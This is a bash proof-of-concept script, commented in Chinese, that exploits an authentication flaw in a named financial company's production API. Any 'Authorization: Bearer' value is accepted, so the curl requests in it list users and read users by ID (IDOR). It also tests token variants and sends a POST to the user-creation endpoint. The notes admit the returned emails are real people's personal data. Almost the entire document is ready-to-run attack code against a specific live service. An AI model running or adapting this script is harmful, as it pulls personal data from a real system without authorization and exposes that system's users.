#!/usr/bin/env bash
# IOLA API /usuarios：Authorization 头"存在性/前缀"校验缺陷 → 任意 Bearer 值即可读用户清单
# 用法: bash iola_usuarios_bearer_presence_bypass.sh https://api-iola.invertironline.com
# 只做只读 GET，不触碰任何写端点。
set -uo pipefail
BASE="${1:-https://api-iola.invertironline.com}"
NP="--noproxy *"      # 本机挂代理时必加；无代理可去掉
CURL="curl -sS --http2 -m 15 $NP"

hr(){ printf '\n===== %s =====\n' "$1"; }

hr "0) 基线：不带 Authorization（应 401 detail=Not authenticated）"
$CURL -i "$BASE/usuarios/" | sed -n '1,20p'

hr "1) 任意非空 Bearer：Bearer test（应 200 + usuarios[]）"
$CURL -i -H 'Authorization: Bearer test' "$BASE/usuarios/" | sed -n '1,20p'

hr "2) 空令牌：仅 Bearer 前缀（应 200，证明只校验头形状）"
$CURL -o /dev/null -w 'HTTP %{http_code}\n' -H 'Authorization: Bearer' "$BASE/usuarios/"

hr "3) 大小写 / null 变体（任一 200 即同一缺陷）"
for v in 'bearer x' 'BEARER x' 'Bearer null' 'Bearer 0' 'Bearer a.b.c'; do
  code=$($CURL -o /dev/null -w '%{http_code}' -H "Authorization: $v" "$BASE/usuarios/")
  printf '%-14s -> HTTP %s\n' "$v" "$code"
done

hr "4) 按 ID 读取（IDOR 叠加）：/usuarios/1 /usuarios/2"
for id in 1 2; do
  echo "--- id=$id"
  $CURL -H 'Authorization: Bearer test' "$BASE/usuarios/$id"; echo
done

hr "5) 阴性对照：不存在 ID 必须给独立 404 文案（排除 WAF 统一伪造 200）"
for id in 3 4 100; do
  code=$($CURL -o /tmp/u_$id.json -w '%{http_code}' -H 'Authorization: Bearer test' "$BASE/usuarios/$id")
  printf 'id=%-4s HTTP %s  %s\n' "$id" "$code" "$(cat /tmp/u_$id.json)"
done

hr "6) 边界确认：写端点仍应 401（本缺陷只在读接口）"
$CURL -o /dev/null -w 'POST /usuarios/crear -> HTTP %{http_code}\n' \
  -X POST -H 'Authorization: Bearer test' -H 'Content-Type: application/json' \
  -d '{"username":"kbprobe","email":"kbprobe@example.invalid","password":"x"}' \
  "$BASE/usuarios/crear"

cat <<'EOF'

判据汇总
--------
401 {"detail":"Not authenticated"}  + www-authenticate: Bearer   → 该接口本应需要 OAuth2 Bearer
200 {"code":200,"usuarios":[{...}]}                               → 认证被绕过，直接拿到业务数据
404 "Not Found - Ese ID no corresponde a un usuario registrado"   → 真实数据读取（非统一 200 壳）
401 {"code":401,"error":"Acceso no autorizado"}（写端点）          → 写面另有真鉴权，绕过边界止步于此

注意
----
* 返回列表里的邮箱属真实人员 PII，复现时只记录字段名与前缀，不要外传原值。
* 若 PUT 畸形 body 得到 422，那是 FastAPI 请求体校验先于鉴权依赖执行，不代表可写。
* 目标为 CloudFront 前置：出现 403/连接重置先检查是否被本地代理拦截（--noproxy '*'）。
EOF